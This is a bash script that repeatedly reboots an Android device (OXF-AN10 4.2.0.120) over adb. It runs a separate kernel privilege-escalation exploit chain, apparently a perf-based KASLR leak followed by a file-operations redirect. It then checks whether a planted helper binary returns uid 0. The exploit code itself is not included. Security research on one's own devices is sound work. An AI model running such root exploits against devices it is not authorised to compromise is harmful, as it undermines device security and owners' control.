#!/usr/bin/env bash
# OXF-AN10 4.2.0.120: fresh-boot retry loop -> perf KASLR -> GhostLock exp64 FOPS route -> hu id check
set -u
ADB="${ADB:-adb}"
ROOT="$(cd "$(dirname "$0")/.." && pwd)"
MAX_ROUNDS="${MAX_ROUNDS:-12}"
mkdir -p "$ROOT/logs"
LOG="$ROOT/logs/root42_$(date +%Y%m%d_%H%M%S).log"
say() { printf '%s\n' "$*" | tee -a "$LOG"; }
sh_() { timeout 25 "$ADB" shell "$@" 2>&1 | tr -d '\r'; }
dev_state() { timeout 10 "$ADB" devices 2>/dev/null | tr -d '\r' | awk 'NR>1 && NF {print $2; exit}'; }
wait_dev() {
  local n=${1:-30} i st
  for ((i=0;i<n;i++)); do
    st=$(dev_state)
    [ "$st" = "device" ] && return 0
    [ "$st" = "offline" ] && timeout 8 "$ADB" reconnect offline >/dev/null 2>&1
    sleep 3
  done
  return 1
}

say "############ OXF-AN10 4.2.0.120 root attempt $(date) ############"
say "ADB=$ADB  ROUNDS=$MAX_ROUNDS  LOG=$LOG"

for ((r=1;r<=MAX_ROUNDS;r++)); do
  say ""
say "===== round $r/$MAX_ROUNDS $(date +%H:%M:%S) ====="
  wait_dev 40 || { say "[!] device not available before round"; exit 3; }
say "  before: $(sh_ 'getprop ro.build.display.id' | head -1)  uptime=$(sh_ 'cut -d. -f1 /proc/uptime' | tr -d ' ')"
  R0=$(sh_ "/data/local/tmp/hu -c 'id -u'" | head -1 | tr -d ' ')
  if [ "$R0" = "0" ]; then say "[OK] already root (hu id -u=0)"; say "ROOT_OK"; exit 0; fi
say "  rebooting for a clean boot..."
timeout 15 "$ADB" reboot >/dev/null 2>&1
sleep 32
ok=0
for i in $(seq 1 100); do
  st=$(dev_state)
  if [ "$st" = "device" ]; then
    bc=$(sh_ "getprop sys.boot_completed" | tr -d ' ')
    up=$(sh_ "cut -d. -f1 /proc/uptime" | tr -d ' ')
    if [ "$bc" = "1" ] && [ -n "$up" ] && [ "$up" -ge 128 ] 2>/dev/null; then ok=1; break; fi
  elif [ "$st" = "offline" ]; then
timeout 8 "$ADB" reconnect offline >/dev/null 2>&1
  fi
  sleep 3
done
if [ "$ok" != "1" ]; then say "[!] boot/window wait failed (state=$st bc=$bc up=$up)"; continue; fi
say "  clean window ready: uptime=${up}s boot_completed=$bc"
sh_ "rm -f /data/local/tmp/.cve_miscfops_poison /data/local/tmp/exp.log" >/dev/null
out="$ROOT/logs/root42_r${r}_$(date +%H%M%S).out"
( cd "$ROOT/oxf_repro" && REPRO_ADB="$ADB" PERF_ROUNDS="${PERF_ROUNDS:-8}" SVC_PERM=1 timeout 170 bash ./run_oxf42.sh 1 --no-magisk --perf ) >"$out" 2>&1
sed 's/\x1b\[[0-9;]*m//g' "$out" | grep -aE '\[perf\] base|判定|提权成功|本轮失败|build config|redirect live|exploit completed|keeper|probe SET_NAME|mismatch|stage failed|leak failed|panic|\[x\]|\[!\]' | tee -a "$LOG"
if ! wait_dev 25; then say "  [!] device offline after exploit"; continue; fi
R=$(sh_ "/data/local/tmp/hu -c 'id -u'" | head -1 | tr -d ' ')
say "  hu id -u => [$R]"
if [ "$R" = "0" ]; then
  say ""
say "ROOT_OK round=$r $(date +%H:%M:%S)  runner_out=$out"
  exit 0
fi
say "  round $r failed; will reboot and retry"
sleep 3
done
say "ROOT_FAILED after $MAX_ROUNDS rounds"
exit 1